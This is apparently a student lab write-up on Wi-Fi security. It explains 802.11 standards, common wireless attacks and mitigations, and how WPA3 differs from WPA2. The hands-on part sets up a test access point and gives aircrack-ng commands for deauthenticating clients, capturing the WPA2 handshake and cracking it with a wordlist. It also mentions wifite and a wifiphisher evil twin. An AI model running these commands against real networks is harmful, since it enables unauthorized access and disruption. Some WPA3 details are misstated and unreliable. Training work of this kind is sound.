1. Learn the basic working of Wi-Fi and its types with various types of attacks on it.

Wi-Fi (Wireless Fidelity) is a technology that allows devices to connect to a local area network (LAN) wirelessly using radio waves. It follows the IEEE 802.11 standards and is widely used for internet connectivity in homes, offices, and public places.

****Basic Working of Wi-Fi****

****Components of a Wi-Fi Network****

Access Point (AP): A device, such as a wireless router, that connects to the internet and broadcasts a Wi-Fi signal.

Client Devices: Devices like smartphones, laptops, tablets, and smart home devices that connect to the Wi-Fi network.

Radio Waves: Wi-Fi transmits data using radio waves, typically in the 2.4 GHz and 5 GHz frequency bands.

****How Wi-Fi Works****

Signal Transmission: The access point broadcasts a wireless signal that covers a specific area.

Connection: Client devices within range detect the Wi-Fi network and can connect to it using the network's SSID (Service Set Identifier) and, if required, a password.

Data Exchange: Once connected, data is exchanged between the client device and the access point, which routes the data to and from the internet.

****Types of Wi-Fi Standards****

802.11a: Operates in the 5 GHz band with speeds up to 54 Mbps.

802.11b: Operates in the 2.4 GHz band with speeds up to 11 Mbps.

802.11g: Operates in the 2.4 GHz band with speeds up to 54 Mbps.

802.11n: Operates in both 2.4 GHz and 5 GHz bands with speeds up to 600 Mbps.

802.11ac: Operates in the 5 GHz band with speeds up to several Gbps.

802.11ax (Wi-Fi 6): Operates in both 2.4 GHz and 5 GHz bands with improved efficiency and speeds up to 9.6 Gbps.

****Types of Wi-Fi Attacks****

****Evil Twin Attack****

Description: An attacker sets up a rogue access point with the same SSID as a legitimate network to trick users into connecting to it.

Impact: Allows the attacker to intercept sensitive data such as passwords and personal information.

****Deauthentication Attack****

Description: The attacker sends deauthentication frames to disconnect clients from a network.

Impact: Disrupts the network connection of legitimate users and can be used to force them to connect to a malicious network.

****WEP/WPA Cracking****

Description: Exploiting weaknesses in WEP (Wired Equivalent Privacy) or WPA (Wi-Fi Protected Access) encryption to gain unauthorized access.

Impact: Allows the attacker to access the network and potentially intercept data.

****Man-in-the-Middle (MitM) Attack****

Description: An attacker intercepts and potentially alters communication between two parties.

Impact: Allows the attacker to eavesdrop on communication, steal sensitive information, or inject malicious content.

****KRACK Attack (Key Reinstallation Attack)****

Description: Exploits vulnerabilities in the WPA2 protocol during the handshake process to reinstall encryption keys.

Impact: Allows the attacker to decrypt data and potentially inject malicious packets.

****Rogue Access Points****

Description: Unauthorized access points set up within a network.

Impact: Provides an entry point for attackers to gain access to the network.

****Mitigating Wi-Fi Attacks****

Use Strong Encryption: Use WPA3 encryption for the best security. If WPA3 is not available, use WPA2 with a strong, unique passphrase.

Disable SSID Broadcasting: Hides the network from casual users, making it less likely to be targeted.

Enable MAC Address Filtering: Only allows specific devices to connect to the network, although this can be spoofed.

Regularly Update Firmware: Ensure that the router and access points are running the latest firmware to protect against known vulnerabilities.

Use VPNs: Encrypts data traffic, making it difficult for attackers to intercept and decipher.

Strong Password Policies: Use strong, unique passwords for both the Wi-Fi network and the router’s administrative interface.

Monitor Network Traffic: Regularly monitor network traffic for unusual activity and unauthorized devices.

Segregate Networks: Use guest networks for visitors and IoT devices to isolate them from the main network.

By understanding the basic workings of Wi-Fi, its various standards, and potential attack vectors, users and administrators can better protect their wireless networks against potential threats.

2.Perform Wi-Fi fingerprinting.

![1](https://github.com/sabu4947/Cyber-Lab/assets/54542719/b796284f-6e9a-4341-87b9-95c3a9cb7d1b)

3.Create an Access point with any Wi-Fi encryption standard and start testing the security of that connection using any Wi-Fi security testing tools, which should include (Aircrack-Ng, Wifite, not limited). Try to capture the 4-way handshake using these methods.

Creating an access point and testing its security requires several steps and tools. Here’s a guide to achieve this:

Step 1: Setting Up the Access Point

Install Necessary Tools:

Ensure you have a Linux distribution installed (e.g., Kali Linux, Ubuntu).
Install hostapd and dnsmasq for setting up the access point.
bash
Copy code
sudo apt-get update
sudo apt-get install hostapd dnsmasq
Configure hostapd:

Create a configuration file for hostapd (e.g., /etc/hostapd/hostapd.conf).
plaintext
Copy code
interface=wlan0
driver=nl80211
ssid=TestAP
hw_mode=g
channel=6
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=YourPassphrase
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
Edit /etc/default/hostapd to set the DAEMON_CONF variable.
plaintext
Copy code
DAEMON_CONF="/etc/hostapd/hostapd.conf"
Configure dnsmasq:

Create a configuration file for dnsmasq (e.g., /etc/dnsmasq.conf).
plaintext
Copy code
interface=wlan0
dhcp-range=192.168.150.2,192.168.150.30,255.255.255.0,24h
Set up Network Interfaces:

Configure /etc/network/interfaces for wlan0.
plaintext
Copy code
auto wlan0
iface wlan0 inet static
address 192.168.150.1
netmask 255.255.255.0
Start the Services:

bash
Copy code
sudo service hostapd start
sudo service dnsmasq start
Step 2: Capturing the 4-Way Handshake
Install Aircrack-ng:

Install aircrack-ng if it is not already installed.
bash
Copy code
sudo apt-get install aircrack-ng
Monitor Mode:

Set your Wi-Fi adapter to monitor mode.
bash
Copy code
sudo airmon-ng start wlan0
Capture Traffic:

Use airodump-ng to capture the handshake.
bash
Copy code
sudo airodump-ng wlan0mon
Identify your target network and note its BSSID and channel.
Start capturing packets on the target network’s channel.
bash
Copy code
sudo airodump-ng -c [channel] --bssid [BSSID] -w capture wlan0mon
Deauthenticate Clients:

Use aireplay-ng to deauthenticate clients and capture the handshake.
bash
Copy code
sudo aireplay-ng --deauth 10 -a [BSSID] wlan0mon
Step 3: Testing Security with Wifite
Install Wifite:

Install wifite if it is not already installed.
bash
Copy code
sudo apt-get install wifite
Run Wifite:

Run wifite to automatically scan and test Wi-Fi networks.
bash
Copy code
sudo wifite
Follow the prompts to select your target network and capture the handshake.
Step 4: Analyzing the Handshake
Crack the Handshake:

Use aircrack-ng to crack the captured handshake file.
bash
Copy code
sudo aircrack-ng -w /path/to/wordlist.txt -b [BSSID] capture*.cap

4. After capturing the required files for testing, use dictionary generation and password cracking tools to crack the Wi-Fi password.

We are using the crunch command

![2](https://github.com/sabu4947/Cyber-Lab/assets/54542719/c243e054-33b4-4470-b63a-f9a08e8b957e)

5. Use Rouge AP (WifiPhisher) to create an Evil twin, perform a basic phishing attack using this rouge AP, and document the difference between the two attacks you have performed.

![3](https://github.com/sabu4947/Cyber-Lab/assets/54542719/16849ec3-ce5b-4ea5-8e15-953a555e1a49)

Now, we start wifiphisher

![4](https://github.com/sabu4947/Cyber-Lab/assets/54542719/01d70ee6-ec7c-448a-8bbd-b577d813f93b)



6. Learn the protocol level working of WPA3 and how it differs from WPA2.

Wi-Fi Protected Access 3 (WPA3) is the latest security protocol for Wi-Fi networks, introduced by the Wi-Fi Alliance to address the limitations of WPA2 and enhance wireless security. Below is a brief overview of how WPA3 works at the protocol level and its key differences from WPA2:

****WPA3 Protocol Level Working****

****Simultaneous Authentication of Equals (SAE)****


WPA3 uses SAE, also known as Dragonfly Key Exchange, for the initial handshake between devices.

SAE is a password-based key exchange protocol that provides forward secrecy, meaning that even if a password is compromised in the future, past sessions remain secure.

SAE resists offline dictionary attacks by ensuring that each attempt to guess a password requires an interaction with the network, making brute-force attacks impractical.

****Enhanced Protection for Public Networks****

WPA3 introduces Opportunistic Wireless Encryption (OWE) for open networks.

OWE encrypts individual connections between the device and the access point, providing encryption without requiring a password.

This enhancement protects users on public Wi-Fi networks from eavesdropping and passive attacks.

****Improved Encryption Strength****

WPA3 mandates the use of 192-bit cryptographic strength in WPA3-Enterprise mode, offering stronger security compared to WPA2.

The use of 256-bit Galois/Counter Mode Protocol (GCMP-256) for encryption and 384-bit HMAC-SHA384 for integrity checking are standard in WPA3-Enterprise.

****Forward Secrecy****

WPA3 ensures that the compromise of one session key does not affect the security of past sessions.

This is achieved through the use of SAE and other key exchange mechanisms that generate unique session keys for each session.

****Differences Between WPA3 and WPA2****

****Handshake Mechanism****

WPA2: Uses the Pre-Shared Key (PSK) method, which is vulnerable to offline dictionary attacks. The 4-way handshake can be captured and subjected to brute-force attacks.

WPA3: Uses SAE for the initial handshake, providing resistance to offline dictionary attacks and offering forward secrecy.

****Encryption and Security****

WPA2: Typically uses AES with CCMP for encryption. WPA2-Enterprise can optionally use 192-bit keys, but this is not mandatory.

WPA3: Mandates stronger encryption, with WPA3-Personal using AES-256 for key derivation and WPA3-Enterprise enforcing 192-bit cryptographic strength.

****Protection for Open Networks****

WPA2: Open networks under WPA2 do not encrypt traffic, making users susceptible to passive eavesdropping.

WPA3: Introduces Opportunistic Wireless Encryption (OWE), which encrypts traffic even on open networks.

****Device Provisioning****

WPA2: Lacks standardized methods for easy and secure device provisioning.

WPA3: Supports Wi-Fi Easy Connect, which simplifies the process of securely adding devices to the network using QR codes or NFC.

****Management Frame Protection****

WPA2: Management Frame Protection (MFP) is optional and not widely implemented.

WPA3: Robust Management Frame Protection (RMFP) is mandatory, protecting against deauthentication and disassociation attacks.

